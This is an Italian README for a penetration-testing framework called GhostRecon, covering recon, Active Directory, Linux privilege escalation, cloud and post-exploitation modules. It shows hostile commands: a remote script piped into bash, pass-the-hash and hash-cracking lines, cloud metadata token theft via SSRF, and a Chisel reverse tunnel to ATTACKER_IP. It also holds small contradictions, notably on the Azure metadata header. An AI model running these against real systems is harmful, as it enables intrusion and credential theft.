
<div align="center">

```
  ░██████╗░██╗  ██╗░█████╗░░██████╗████████╗  ██████╗░███████╗░█████╗░░█████╗░███╗░░██╗
  ██╔════╝░██║  ██║██╔══██╗██╔════╝╚══██╔══╝  ██╔══██╗██╔════╝██╔══██╗██╔══██╗████╗░██║
  ██║░░██╗░███████║██║░░██║╚█████╗░░░░██║░░░  ██████╔╝█████╗░░██║░░╚═╝██║░░██║██╔██╗██║
  ██║░░╚██╗██╔══██║██║░░██║░╚═══██╗░░░██║░░░  ██╔══██╗██╔══╝░░██║░░██╗██║░░██║██║╚████║
  ╚██████╔╝██║░░██║╚█████╔╝██████╔╝░░░██║░░░  ██║░░██║███████╗╚█████╔╝╚█████╔╝██║░╚███║
  ░╚═════╝░╚═╝░░╚═╝░╚════╝░╚═════╝░░░░╚═╝░░░  ╚═╝░░╚═╝╚══════╝░╚════╝░░╚════╝░╚═╝░░╚══╝

            ☠   by SilentGhostline · dderosa · v3.0   ☠
```

**GhostRecon v3.0**

*Professional Penetration Testing Framework*

[![Author](https://img.shields.io/badge/author-dderosa-blueviolet)](https://linkedin.com/in/dderosa87)
[![HTB](https://img.shields.io/badge/HTB-SilentGhostline-green)](https://app.hackthebox.com/profile/SilentGhostline)
[![Python](https://img.shields.io/badge/python-3.10%2B-blue)](https://python.org)
[![License](https://img.shields.io/badge/license-MIT-lightgrey)](LICENSE)

</div>

---

## 📋 Indice

- [Descrizione](#-descrizione)
- [Struttura del progetto](#-struttura-del-progetto)
- [Installazione](#-installazione)
- [Avvio rapido](#-avvio-rapido)
- [Setup sessione](#-setup-sessione)
- [Moduli — Guida completa](#-moduli---guida-completa)
  - [Recon / Network](#recon--network)
  - [Windows / Active Directory](#windows--active-directory)
  - [Linux / Unix](#linux--unix)
  - [Cloud](#cloud)
  - [Post-Exploitation](#post-exploitation)
- [Background Jobs](#-background-jobs)
- [Database e Alert](#-database-e-alert)
- [Report](#-report)
- [Persist & Resume](#-persist--resume)
- [AI Assistant (stub) — ⚠️ NON ATTIVO in v3.0](#-ai-assistant-stub)
- [Workflow tipico — HTB/CTF](#-workflow-tipico--htbctf)
- [Workflow tipico — AD / Active Directory](#-workflow-tipico--ad--active-directory)
- [Workflow tipico — Cloud](#-workflow-tipico--cloud)
- [FAQ & Troubleshooting](#-faq--troubleshooting)

---

## 🎯 Descrizione

**GhostRecon** è un framework di penetration testing modulare scritto in Python 3, progettato per ambienti **black box**, **gray box** e **white box**.

Caratteristiche principali:

| Feature | Dettaglio |
|---------|-----------|
| 🧩 Modulare | Ogni fase in un modulo separato, importabile indipendentemente |
| ⚡ Background Jobs | Tool lenti (amass, feroxbuster, bloodhound) in thread separati |
| 🗄️ SQLite embedded | Tutti i findings salvati automaticamente nel DB locale |
| 🚨 Alert engine | Banner ANSI rosso lampeggiante per CVSS ≥9, arancione per ≥7 |
| 📊 Report HTML | Report dark-themed con tutti i findings, porte, credenziali |
| 💾 Persist/Resume | Sessione salvata su JSON — riprendi da dove eri rimasto |
| 🌐 Multi-target | Supporto più IP nella stessa sessione |
| 🤖 AI stub (**NON ATTIVO v3.0**) | Interfaccia predisposta per Ollama — richiede abilitazione manuale, integrazione completa in v3.0 |

> ⚠️ **Uso etico**: Questo tool è progettato esclusivamente per ambienti autorizzati (CTF, lab, pentest con permesso scritto). L'autore non si assume responsabilità per usi impropri.

---

## 📁 Struttura del progetto

```
ghostrecon/
├── main.py                    ← Entry point principale
├── ai_stub.py                 ← AI assistant stub (Ollama ready)
├── install.sh                 ← Script installazione dipendenze
├── README.md                  ← Questo file
├── config/
│   └── config.yaml            ← Configurazione globale
├── modules/
│   ├── core/
│   │   ├── session.py         ← SessionManager + ScopeEngine
│   │   └── job_manager.py     ← Background jobs (ThreadPoolExecutor)
│   ├── recon/
│   │   ├── nmap_scan.py       ← 19 tipi di scansione nmap
│   │   ├── dns_recon.py       ← DNS, subfinder, amass, crt.sh
│   │   ├── web_enum.py        ← gobuster, ffuf, nikto, wpscan, sqlmap
│   │   └── osint.py           ← Shodan, Censys, dorks, Hunter.io
│   ├── windows/
│   │   ├── smb_enum.py        ← enum4linux, CME, smbmap, PTH
│   │   ├── ldap_enum.py       ← ldapsearch, SPNs, AS-REP, LAPS
│   │   ├── kerberos.py        ← kerbrute, roasting, golden/silver ticket
│   │   ├── bloodhound.py      ← bloodhound-python, cypher queries
│   │   └── pass_attacks.py    ← secretsdump, psexec, evil-winrm
│   ├── linux/
│   │   ├── linux_enum.py      ← SSH, FTP, NFS, SNMP, SMTP
│   │   └── privesc.py         ← linpeas, pspy, SUID, sudo, GTFOBins
│   ├── cloud/
│   │   ├── aws_enum.py        ← IMDS, IAM, S3, EC2, Lambda
│   │   ├── azure_enum.py      ← IMDS, AAD, blob storage, Key Vault
│   │   └── gcp_enum.py        ← metadata, IAM, GCS, GCR
│   ├── post/
│   │   └── post_exploit.py    ← creds, hash crack, exploit suggest, revshell
│   └── output/
│       ├── ui.py              ← Banner, colori ANSI, menu helpers
│       ├── utils.py           ← run/run_live, wordlists, validatori
│       ├── findings_db.py     ← SQLite: hosts/ports/vulns/creds/loot
│       ├── alert_engine.py    ← Vuln detection + banner colorati
│       └── report.py          ← TXT + Markdown + HTML + /etc/hosts
└── [sessione_output]/         ← Creata automaticamente per ogni sessione
    ├── session.json
    ├── findings.db
    ├── REPORT.html
    ├── REPORT.md
    ├── REPORT.txt
    ├── loot/
    └── *.txt                  ← Output dei singoli tool
```

---

## ⚙️ Installazione

### Requisiti minimi

- Python 3.10+
- Linux (Kali, Parrot OS, Ubuntu 22.04+)
- Root consigliato per nmap SYN scan e modifica `/etc/hosts`

### Installazione automatica (consigliata)

```bash
git clone https://github.com/SilentGhostline/ghostrecon.git
cd ghostrecon
sudo bash install.sh
```

Lo script installa automaticamente:
- **APT**: nmap, gobuster, ffuf, feroxbuster, nikto, hydra, hashcat, john, sqlmap, ldap-utils, snmp, enum4linux...
- **pip**: impacket, bloodhound, crackmapexec, ldapdomaindump, shodan, boto3...
- **Go**: subfinder, nuclei, kerbrute, amass
- **Gems**: wpscan, evil-winrm
- **SecLists** (se non presenti)
- **Chisel** (tunneling)

### Installazione selettiva

```bash
sudo bash install.sh apt      # solo pacchetti di sistema
sudo bash install.sh python   # solo pacchetti Python
sudo bash install.sh go       # solo tool Go
sudo bash install.sh gems     # solo Ruby gems
```

### Dipendenze Python manuali

```bash
pip3 install impacket bloodhound ldapdomaindump shodan censys boto3
```

---

## 🚀 Avvio rapido

```bash
# Avvio interattivo base
sudo python3 main.py

# Con IP target già specificato
sudo python3 main.py -t 10.10.11.100

# Con OS e scope noti
sudo python3 main.py -t 10.10.11.100 --os windows --scope gray

# Riprendi una sessione precedente
sudo python3 main.py --resume ./recon_10_10_11_100_20240101/session.json

# Con hostname noti
sudo python3 main.py -t 10.10.11.100 --add-host corp.local dc01.corp.local
```

### Parametri CLI

| Parametro | Descrizione | Default |
|-----------|-------------|---------|
| `-t`, `--target` | IP o CIDR target | interattivo |
| `--os` | OS forzato: `auto`, `linux`, `windows`, `cloud` | `auto` |
| `--scope` | Tipo engagement: `black`, `gray`, `white` | `black` |
| `--add-host` | Hostname noti (multipli separati da spazio) | — |
| `--resume` | Path session.json da riprendere | — |
| `--no-color` | Disabilita colori ANSI (log file) | — |

---

## 🔧 Setup sessione

All'avvio, il framework guida attraverso un setup interattivo:

```
1. IP Target
   → Inserisci IP singolo (10.10.11.100) o CIDR (10.10.10.0/24)
   → Per multi-target: 10.10.11.100,10.10.11.101

2. OS Detection
   → Auto-detect via TTL (ping)
   → Override manuale: Linux / Windows / Cloud

3. Scope
   ┌─────────────────────────────────────────────────────┐
   │ BLACK BOX  → Nessuna info, discovery cieco          │
   │ GRAY BOX   → Credenziali parziali note              │
   │ WHITE BOX  → Accesso completo, code review          │
   └─────────────────────────────────────────────────────┘
   Il scope adatta i SUGGERIMENTI, non blocca i moduli.

4. Hostnames noti (opzionale)
   → Aggiunti automaticamente a /etc/hosts al termine

5. Credenziali iniziali (gray/white box)
   → Username:Password inseriti subito in sessione

6. Cloud provider (se OS=cloud)
   → AWS / Azure / GCP / Auto-detect
```

Dopo il setup, il framework crea:
```
recon_10_10_11_100_20240601_143022/
├── session.json      ← stato completo
└── findings.db       ← database SQLite
```

---

## 📚 Moduli — Guida completa

### Recon / Network

#### 1. Nmap Scan

19 tipi di scansione disponibili. Tutte supportano esecuzione in background (prefisso `b` + numero).

| # | Nome | Flag principali | Quando usarlo |
|---|------|----------------|---------------|
| 1 | Fast Scan | `-sV -sC --open -T4 -Pn` | Sempre come primo scan |
| 2 | Full Port Scan | `-p- --open -T4` | Dopo fast, per porte nascoste |
| 3 | Version + Scripts | `-sV -sC` su porte custom | Quando hai già le porte |
| 4 | OS Detection | `-O` | Per confermare OS via fingerprint |
| 5 | Vuln Scripts | `--script vuln` | Dopo aver le porte note |
| 6 | SMB Scripts | `-p 139,445 --script smb-*` | Target Windows con SMB aperto |
| 7 | SMB Vuln (EternalBlue) | `--script smb-vuln-ms17-010` | Check MS17-010 rapido |
| 8 | UDP Top 100 | `-sU --top-ports 100` | Quando TCP non basta |
| 9 | Stealth SYN | `-sS` (root) | Ambienti IDS-aware |
| 10 | Aggressive | `-A` | Lab/CTF dove il rumore non importa |
| 11 | HTTP/HTTPS | `--script http-*` | Su porte web |
| 12 | FTP Scripts | `--script ftp-anon,ftp-vuln-*` | FTP presente |
| 13 | LDAP/Kerberos | `--script ldap-rootdse,krb5-*` | AD target |
| 14 | SSH | `--script ssh-*` | SSH presente |
| 15 | SNMP | `-sU -p 161 --script snmp-*` | Dispositivi network |
| 16 | RDP | `--script rdp-vuln-*` | RDP presente |
| 17 | Database | `-p 1433,3306,5432,6379,27017` | DB services |
| 18 | Firewall Evasion | `-f -D RND:5 -T2` | IDS/firewall evasion |
| 19 | Personalizzato | flag manuali | Qualsiasi caso custom |

**Esempio workflow nmap:**
```
1. Fast Scan → identifica porte aperte
2. Full Port Scan (background) → mentre lavori su altro
3. Version + Scripts → su porte identificate
4. Vuln Scripts → su tutte le porte note
```

**Background jobs:**
```
Inserisci b2 invece di 2 per eseguire il Full Port Scan in background.
Il framework continua a rispondere mentre nmap gira.
```

---

#### 2. DNS Recon

| Tool | Cosa fa | Quando usarlo |
|------|---------|---------------|
| Reverse DNS + dig | PTR, A, MX, NS, TXT, SOA | Sempre come primo step |
| subfinder | Subdomain discovery passivo | Quando hai un dominio |
| amass | Subdomain enum attivo/passivo | Per enumerazione profonda |
| theHarvester | Email, host, IP da OSINT | OSINT iniziale |
| dnsrecon | Brute force + zone transfer | Dopo aver il dominio |
| whois | Dati registrante | Info sul target |
| crt.sh | Certificate transparency | Trova subdomini nascosti |
| Zone Transfer (AXFR) | Tenta trasferimento zona | Misconfig DNS servers |
| DNS Brute Force | ffuf/gobuster DNS mode | Subdomini non pubblici |

**Flusso tipico DNS:**
```
1. Reverse DNS → ottieni hostname base
2. crt.sh → subdomini dai certificati SSL (passivo, zero rumore)
3. subfinder → subdomain discovery passivo
4. Zone Transfer → tenta su tutti i nameserver trovati
5. Brute Force → wordlist subdomini medi/grandi
```

---

#### 3. Web Enumeration

| Tool | Scopo | Note |
|------|-------|------|
| whatweb | Fingerprint CMS/tecnologie | Primo step su qualsiasi web |
| curl headers | Analisi header HTTP | Rivela server, tech stack |
| gobuster dir | Directory brute force | Affidabile, ben bilanciato |
| ffuf dir | Fast fuzzing | Più veloce di gobuster |
| feroxbuster | Recursive fuzzing | Per strutture profonde |
| nikto | Vuln scanner web classico | Check misconfig/vuln noti |
| WPScan | WordPress specifico | Solo se CMS è WordPress |
| SQLMap | SQL injection | Su form o parametri GET/POST |
| ffuf vhost | VHost discovery | Quando ci sono vhost nascosti |
| nuclei | Template-based vuln scan | Scan completo automatico |
| Screenshot | Cattura visiva | Documentazione |

**Workflow web:**
```
1. whatweb → identifica CMS e tecnologie
2. curl headers → verifica header di sicurezza
3. gobuster/ffuf → directory brute force
4. Se WordPress → WPScan con API token
5. nikto → check rapido vulnerabilità note
6. nuclei → scan approfondito (background)
7. ffuf vhost → se ci sono virtualhost
8. SQLMap → su parametri sospetti
```

**Selezione wordlist:**
- `common` (~4.000 voci): scan rapido, meno rumore
- `medium` (~220.000 voci): bilanciato, consigliato
- `large` (~1.2M voci): completo, lento

**Trick vhost:**
Quando trovi `10.10.11.100` e il sito risponde con un hostname,
aggiungi il dominio base nel setup e usa `ffuf vhost` per trovare
subdomini che rispondono solo via `Host:` header.

---

#### 4. OSINT

| Tool | Fonte | Cosa ottieni |
|------|-------|--------------|
| Shodan | Database scansioni internet | Porte, banner, CVE, geo |
| Censys | Scansioni certificate/banner | Simile a Shodan |
| Google Dorks | Google Search | File esposti, login, backup |
| Hunter.io | Email database | Email dipendenti azienda |
| Recon-NG | Framework OSINT | Aggregatore multi-source |
| Maltego | Graph OSINT | Visualizzazione relazioni |
| LinkedIn OSINT | Google + LinkedIn | Dipendenti, ruoli, tecnologie |
| Wayback Machine | Internet Archive | URL storici, config vecchie |
| ASN / BGP | Team Cymru + BGPView | Routing, IP range azienda |

**Google Dorks — pattern più efficaci:**
```
site:target.com filetype:env          → file .env con credenziali
site:target.com intitle:"index of"   → directory listing
site:target.com "password"           → password in chiaro
"target.com" site:pastebin.com       → leak su Pastebin
"target.com" site:github.com         → codice sorgente pubblico
```

---

### Windows / Active Directory

#### 5. SMB Enumeration

**Prerequisiti:** Porta 445 (o 139) aperta.

| Tool | Credenziali | Cosa ottieni |
|------|-------------|--------------|
| enum4linux-ng | null o valide | Utenti, share, OS, policy |
| CME basic | null o valide | Info SMB base, firma |
| smbclient -L | null o valide | Lista share |
| smbmap | qualsiasi | Permessi lettura/scrittura share |
| CME users | valide | Lista utenti AD via RPC |
| CME password spray | lista user + pwd | Credenziali valide |
| CME pass-the-hash | user + NTLM hash | Autenticazione senza password |
| CME spider | valide + write | Scarica file dalle share |
| impacket lookupsid | null o valide | Enum SID locale → utenti |
| nmap SMB vuln | nessuna | EternalBlue, MS08-067 |
| rpcclient | null o valide | Query RPC interattive |

**Flusso SMB:**
```
1. enum4linux-ng → enumerazione completa (utenti, share, policy)
2. smbmap → verifica permessi lettura/scrittura
3. nmap SMB vuln → controlla EternalBlue
4. Se hai utenti → CME password spray (attenzione lockout!)
5. Se hai hash → CME pass-the-hash
6. Se Pwn3d! → secretsdump → dump tutti gli hash
```

> ⚠️ **Password spray e lockout**: Prima verifica con `ldap_enum → Password Policy` il lockout threshold. Se è 0 (nessun lockout) puoi spruzzare liberamente. Altrimenti aspetta il reset time tra ogni tentativo.

---

#### 6. LDAP / AD Enumeration

**Prerequisiti:** Porta 389 (LDAP) o 636 (LDAPS) aperta, dominio noto.

| Query | Cosa ottieni | Richiede creds |
|-------|--------------|----------------|
| Rootdse | Versione DC, functional level | No |
| Utenti | sAMAccountName, UPN, descrizioni | Spesso no |
| Gruppi | Tutti i gruppi + membri | Spesso no |
| Computer | Hostname computer nel dominio | Spesso no |
| Domain Admins | Membri gruppo privilegiato | No |
| SPNs | Candidati Kerberoasting | No |
| AS-REP users | Utenti senza pre-auth | No |
| Password Policy | Lockout, lunghezza min | No |
| LAPS | Password admin locale | Sì (privilegiato) |

**Flusso LDAP:**
```
1. Rootdse → info base DC (anonimo)
2. Utenti → lista completa AD (spesso anonimo)
3. Password Policy → threshold lockout prima di spray
4. SPNs → identifica candidati Kerberoasting
5. AS-REP → utenti senza pre-auth (non richiedono creds!)
6. Domain Admins → target finale
7. ldapdomaindump → dump completo in HTML (background)
```

**Nota importante su SPNs e AS-REP:**
- **AS-REP Roasting**: Non richiede credenziali. Funziona su utenti con flag `DONT_REQUIRE_PREAUTH`. Vai subito su `Kerberos → AS-REP Roasting`.
- **Kerberoasting**: Richiede credenziali valide (anche utente normale). Vai su `Kerberos → Kerberoasting`.

---

#### 7. Kerberos Attacks

| Attacco | Prerequisiti | Output |
|---------|-------------|--------|
| kerbrute enum | Wordlist utenti | Utenti AD validi |
| kerbrute spray | Lista utenti + password | Credenziali valide |
| AS-REP Roasting | Lista utenti (no creds) | Hash `$krb5asrep$` |
| Kerberoasting | Credenziali utente | Hash `$krb5tgs$` |
| getTGT | Username + password/hash | File `.ccache` TGT |
| Pass-the-Ticket | File `.ccache` | Autenticazione via ticket |
| Golden Ticket | Hash krbtgt + Domain SID | TGT falso per qualsiasi utente |
| Silver Ticket | Hash service account + SID | TGS falso per servizio specifico |
| Overpass-the-Hash | NTLM hash | TGT da hash |

**Flusso Kerberos tipico:**
```
1. LDAP → identifica utenti AS-REP roastable
2. AS-REP Roasting → ottieni hash (senza creds!)
3. Crack hash con hashcat -m 18200
4. Con creds → Kerberoasting → hash TGS
5. Crack hash con hashcat -m 13100
6. Con creds privilegiato → secretsdump → hash krbtgt
7. Golden Ticket per persistenza
```

**Crack hash Kerberos:**
```bash
# AS-REP hashes
hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt

# Kerberoast TGS hashes
hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt

# Con regole (più efficace)
hashcat -m 18200 hashes.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule
```

---

#### 8. BloodHound

BloodHound visualizza graficamente i percorsi di attacco nel dominio AD.

**Raccolta dati:**
```
1. BloodHound → bloodhound-python (remote)
   → inserisci credenziali AD
   → sceglie collection method: All (completo) o DCOnly (stealth)
   → genera file ZIP
```

**Importazione e analisi:**
```
1. Avvia neo4j: BloodHound → Avvia neo4j + BloodHound
2. Apri BloodHound GUI
3. Drag & drop del file ZIP generato
4. Usa le query pre-built:
   - Shortest Path to Domain Admins
   - AS-REP Roastable Users
   - Kerberoastable Users
   - Computers where DA has sessions
```

**Query Cypher utili (già incluse nel modulo):**
- Percorso più breve verso Domain Admins
- Utenti con diritti DCSync
- Unconstrained/Constrained delegation
- ACL pericolose su oggetti AD

---

#### 9. Lateral Movement

| Tool | Protocollo | Accesso ottenuto | Requisiti |
|------|-----------|-----------------|-----------|
| secretsdump | SMB | Hash NTLM di tutti gli utenti | Admin locale |
| psexec.py | SMB | Shell SYSTEM interattiva | Admin locale |
| wmiexec.py | WMI | Semi-shell (meno rumoroso) | Admin locale |
| smbexec.py | SMB | Shell via service (più stealth) | Admin locale |
| evil-winrm | WinRM | Shell PowerShell full | WinRM abilitato |
| xfreerdp | RDP | Desktop grafico | RDP abilitato |
| atexec.py | Task Sched. | Comando singolo | Admin locale |
| CME exec | SMB/WMI | Comando singolo | Admin locale |
| Hydra | Vari | Brute force | Porta aperta |

**Pass-the-Hash:**
```bash
# Con CME
crackmapexec smb 10.10.11.100 -u Administrator -H NTLM_HASH

# Con impacket
psexec.py -hashes :NTLM_HASH Administrator@10.10.11.100

# Con evil-winrm
evil-winrm -i 10.10.11.100 -u Administrator -H NTLM_HASH
```

---

### Linux / Unix

#### 10. Linux Enumeration

| Modulo | Porte | Tool usati |
|--------|-------|-----------|
| SSH enum | 22 | nmap scripts, hydra |
| FTP enum | 21 | nmap scripts, ftp client |
| NFS enum | 111, 2049 | showmount, nmap |
| SNMP enum | 161/UDP | snmpwalk, onesixtyone, nmap |
| SMTP enum | 25, 465, 587 | nmap, smtp-user-enum |
| RPC enum | 111 | rpcinfo, nmap |
| rsync enum | 873 | rsync client |
| IMAP/POP3 | 110, 143, 993, 995 | nmap scripts |
| Finger | 79 | finger client |

**Check priorità Linux:**
```
1. FTP → anonimo? → lista files
2. NFS → showmount → share world-readable?
3. SNMP → community "public" → dump MIB
4. SMTP → VRFY utenti validi
5. SSH → versione, auth methods
```

---

#### 11. Privilege Escalation Linux

> ℹ️ Tutti i comandi di questa sezione vanno eseguiti **sull'host compromesso**, non dal tuo sistema.

**Flusso standard privesc Linux:**

```
1. linpeas.sh → esegui e salva output completo
   curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | bash

2. sudo -l → verifica permessi sudo
   Cerca pattern in: /etc/sudoers, NOPASSWD, env_keep

3. SUID finder → cerca binari SUID
   find / -perm -u=s -type f 2>/dev/null
   → Controlla GTFOBins per ognuno

4. pspy → process monitor senza root
   Cerca cron jobs root che eseguono script scrivibili

5. Capabilities
   getcap -r / 2>/dev/null

6. Crontab enum → script root scrivibili
   cat /etc/crontab; ls -la /etc/cron.*

7. Kernel check
   uname -a → searchsploit / linux-exploit-suggester
```

**GTFOBins lookup:** Il modulo include un browser interno che cerca il binario su `gtfobins.github.io` e mostra i comandi di exploit.

---

### Cloud

#### 12. AWS Enumeration

**Entry point 1 — SSRF su EC2:**
```
Se hai SSRF su un'istanza EC2, prova:
http://169.254.169.254/latest/meta-data/iam/security-credentials/

1. Ottieni il nome del ruolo IAM
2. Richiedi le credenziali temporanee:
   http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME

3. Configura AWS CLI:
   export AWS_ACCESS_KEY_ID=...
   export AWS_SECRET_ACCESS_KEY=...
   export AWS_SESSION_TOKEN=...

4. Usa i moduli IAM/S3/EC2 del framework
```

**Entry point 2 — Chiavi trovate:**
```
1. File .env, config.yaml, codice sorgente
2. Configura: aws configure
3. Verifica identità: aws sts get-caller-identity
4. Usa i moduli del framework per enum completa
```

**Priorità AWS:**
```
1. STS identity → capisco chi sono
2. S3 buckets → cerca bucket pubblici + contenuto sensibile
3. IAM enum → users, roles, policies
4. Secrets Manager → segreti esposti
5. EC2 → istanze, security groups con 0.0.0.0/0
6. Lambda → funzioni con trigger HTTP pubblico
```

**S3 bucket brute force:** Il modulo testa automaticamente nomi comuni basati sull'azienda target (`company-dev`, `company-backup`, `company-data`, ecc.)

---

#### 13. Azure Enumeration

**Entry point — SSRF su Azure VM:**
```
Header obbligatorio: Metadata-Flavor: Google (sic — anche su Azure)
Endpoint: http://169.254.169.254/metadata/identity/oauth2/token

curl -s -H "Metadata: true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
```

**Priorità Azure:**
```
1. IMDS → managed identity token
2. az account show → verifica identità
3. AAD enum → users, groups, service principals
4. Storage → blob containers pubblici
5. Key Vault → segreti esposti
6. Role assignments → chi ha accesso a cosa
```

**Tool specializzati Azure:**
| Tool | Install | Uso |
|------|---------|-----|
| ROADtools | `pip install roadtools` | Dump completo AAD |
| AzureHound | GitHub release | BloodHound per Azure |
| MicroBurst | PowerShell | Storage, function enum |
| ScoutSuite | `pip install scoutsuite` | Audit multi-cloud |

---

#### 14. GCP Enumeration

**Entry point — SSRF su GCE:**
```
Header obbligatorio: Metadata-Flavor: Google
Endpoint: http://metadata.google.internal/computeMetadata/v1/

# Token service account:
curl -s -H "Metadata-Flavor: Google" \
  "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
```

**Priorità GCP:**
```
1. Metadata → service account token
2. gcloud config → identità attuale
3. Projects → lista progetti accessibili
4. IAM → service accounts, role bindings
5. GCS → bucket pubblici (gsutil ls)
6. GCR → immagini Docker esposte
```

---

### Post-Exploitation

#### 15. Post-Exploitation Menu

| Funzione | Descrizione |
|----------|-------------|
| Credenziali salvate | Mostra tutto: utenti, password, hash dalla sessione e dal DB |
| Hash cracking | hashcat o john su hash in sessione/loot, autodetect tipo |
| Exploit suggester | Suggerisce exploit da porte e servizi scoperti |
| searchsploit | Ricerca in ExploitDB locale |
| Metasploit launcher | Tips comandi MSF + apertura msfconsole |
| Loot manager | Visualizza files in `loot/` e nel DB |
| DB Summary | Riepilogo numerico di tutti i findings |
| Export JSON | Esporta tutto il DB in JSON strutturato |
| Pivot / Tunneling | Tips Chisel, Ligolo-ng, SSH dynamic forwarding |
| Reverse shell gen | Genera one-liner per bash, python3, nc, php, perl, PowerShell |

**Reverse shell generator:**
Il modulo rileva automaticamente il tuo IP e genera una shell per ogni linguaggio comune, pronta da incollare sull'host compromesso.

**Pivot con Chisel:**
```bash
# Attaccante (server):
./chisel server -p 9001 --reverse

# Target (client):
./chisel client ATTACKER_IP:9001 R:1080:socks

# Usa il proxy SOCKS5:
proxychains4 nmap -sT -Pn 192.168.1.0/24
```

---

## ⚡ Background Jobs

Il framework usa un `ThreadPoolExecutor` con 4 worker (configurabile in `config.yaml`).

**Come usare i background jobs:**

1. Nei moduli che lo supportano, inserisci `b` + numero (es: `b2` per Full Port Scan in background)
2. Oppure quando ti viene chiesto "Eseguire in background?" rispondi `y`

**Gestione jobs:**
```
Menu principale → 17. Job Manager
  1. Mostra output di un job   ← leggi file output in tempo reale
  2. Kill un job               ← termina il processo
  3. Attendi tutti i job       ← blocca fino al completamento
  4. Refresh                   ← aggiorna stato
```

**Status bar:** Nella schermata principale, una barra mostra i job attivi con stato (QUEUED/RUNNING/DONE/FAILED) e tempo trascorso.

**Tutti i job vengono salvati nel DB** con output, stato e findings estratti automaticamente.

---

## 🗄️ Database e Alert

### Findings DB (SQLite)

Il database `findings.db` viene creato nella cartella di output e contiene:

| Tabella | Contenuto |
|---------|-----------|
| `hosts` | IP, hostname, OS, dominio, scope |
| `ports` | Porta, protocollo, servizio, versione, banner |
| `vulns` | Nome, CVSS, severity, descrizione, output grezzo |
| `creds` | Username, password, hash, tipo, servizio, dominio |
| `loot` | Tipo, nome, contenuto, path file |
| `timeline` | Log cronologico di ogni azione |
| `jobs` | Storia completa dei background jobs |

**Accesso diretto al DB (fuori dal framework):**
```bash
sqlite3 recon_SESSION/findings.db

.tables
SELECT * FROM vulns ORDER BY cvss DESC;
SELECT username, password, service FROM creds;
SELECT port, service FROM ports WHERE host_ip='10.10.11.100';
```

### Alert Engine

Il sistema di alert analizza **automaticamente l'output di ogni tool** cercando:

- **Vulnerabilità note** (dizionario KNOWN_VULNS): EternalBlue, Zerologon, Log4Shell, BlueKeep, Follina, CitrixBleed, ecc.
- **Pattern generici**: RCE, SQL injection, SSRF, XXE, deserializzazione, path traversal
- **Misconfig servizi**: FTP anonimo, Redis no-auth, MongoDB no-auth, SNMP public

**Livelli di alert:**

| Livello | CVSS | Visualizzazione |
|---------|------|----------------|
| 🔴 CRITICAL | ≥ 9.0 | Banner rosso lampeggiante a tutta larghezza |
| 🟠 HIGH | ≥ 7.0 | Banner arancione |
| 🟡 MEDIUM | ≥ 4.0 | Riga gialla |
| 🟢 LOW | < 4.0 | Riga ciano |

Ogni alert viene **scritto immediatamente nel DB** con host, porta, CVSS e output grezzo.

---

## 📊 Report

Il report engine genera **3 formati** in una sola operazione:

### REPORT.txt
Report testuale semplice, utile per log o condivisione rapida.

### REPORT.md
Markdown con tabelle formattate, compatibile con GitHub, Notion, Obsidian.

### REPORT.html (dark-themed)
Report HTML interattivo con:
- Header con brand GhostRecon (teschi, verde matrix, firma dderosa)
- Card di riepilogo con colori severity
- Tabella porte open
- Tabella vulnerabilità con badge colorati
- Tabella credenziali trovate
- Lista hostname
- Footer firmato

**Generazione report:**
```
Menu principale → 18. Generate Report
```

Oppure all'uscita, il framework chiede automaticamente se generare il report finale.

### /etc/hosts aggiornamento
Se sei root, il framework offre di aggiungere automaticamente tutti gli hostname scoperti in `/etc/hosts`.

---

## 💾 Persist & Resume

### Salvataggio manuale
```
Menu principale → 20. Save Session
```

### Salvataggio automatico
Il framework salva la sessione automaticamente all'uscita (scelta 0 dal menu).

### Ripresa sessione
```bash
sudo python3 main.py --resume ./recon_10_10_11_100_20240601_143022/session.json
```

Il resume ripristina:
- IP target e lista target multipli
- OS type e scope
- Porte note
- Hostname e dominio
- Utenti, password, hash
- Reference al DB SQLite

---

## 🤖 AI Assistant (stub)

> ### ⚠️ NON ATTIVO IN QUESTA VERSIONE (v3.0)
>
> Il modulo AI **esiste nel codice** (`ai_stub.py`) ed è accessibile dal menu principale,
> ma **non fa nulla di reale** finché non viene configurato manualmente.
>
> Se entri nel menu "AI Assistant" senza averlo abilitato, vedrai solo
> avvisi e suggerimenti statici basati sulle porte scoperte — nessun modello AI viene chiamato.
>
> **L'integrazione completa è pianificata per la v3.0.**

### Stato attuale in v3.0

| Cosa funziona | Cosa NON funziona |
|--------------|-------------------|
| Voce nel menu principale | Chiamata reale a un LLM |
| Suggerimenti statici da porte/scope | Analisi AI dei findings |
| Stub con interfacce già definite | `suggest_next_step()` intelligente |
| Codice predisposto per Ollama | `explain_vuln()` con LLM |

### Come abilitarlo manualmente (opzionale, non supportato in v3.0)

Se vuoi sperimentare l'integrazione AI prima della v3.0, puoi farlo manualmente seguendo questi passi. **Non è testato ufficialmente in questa versione.**

**Passo 1 — Installa Ollama**
```bash
curl -fsSL https://ollama.ai/install.sh | sh
```

**Passo 2 — Scarica un modello**
```bash
# Consigliato: llama3 (bilanciato tra qualità e velocità)
ollama pull llama3

# Alternativa leggera (meno RAM richiesta)
ollama pull mistral

# Specializzato per codice/sicurezza
ollama pull codellama
```

**Passo 3 — Avvia il server Ollama**
```bash
# In background
ollama serve &

# Verifica che sia in ascolto
curl http://localhost:11434/api/tags
```

**Passo 4 — Modifica `ai_stub.py`**

Apri il file e cambia queste due righe:
```python
# PRIMA (default v3.0 — AI disabilitata):
ENABLED       = False
DEFAULT_MODEL = "llama3"

# DOPO (AI abilitata):
ENABLED       = True
DEFAULT_MODEL = "llama3"   # oppure "mistral", "codellama", ecc.
```

**Passo 5 — Verifica**
```bash
# Testa che Ollama risponda
curl -s http://localhost:11434/api/generate \
  -d '{"model":"llama3","prompt":"hello","stream":false}' | python3 -m json.tool
```

### Funzionalità disponibili (solo se abilitato)

| Funzione | Descrizione |
|----------|-------------|
| `analyze_findings()` | Analisi AI delle vulnerabilità trovate nella sessione |
| `suggest_next_step()` | Suggerisce la prossima tecnica in base a porte/OS/scope |
| `explain_vuln()` | Spiega una CVE/vulnerabilità e i passi di exploitation |
| Chat libera | Domanda libera al modello locale |

### Requisiti hardware minimi (per Ollama)

| Modello | RAM minima | Note |
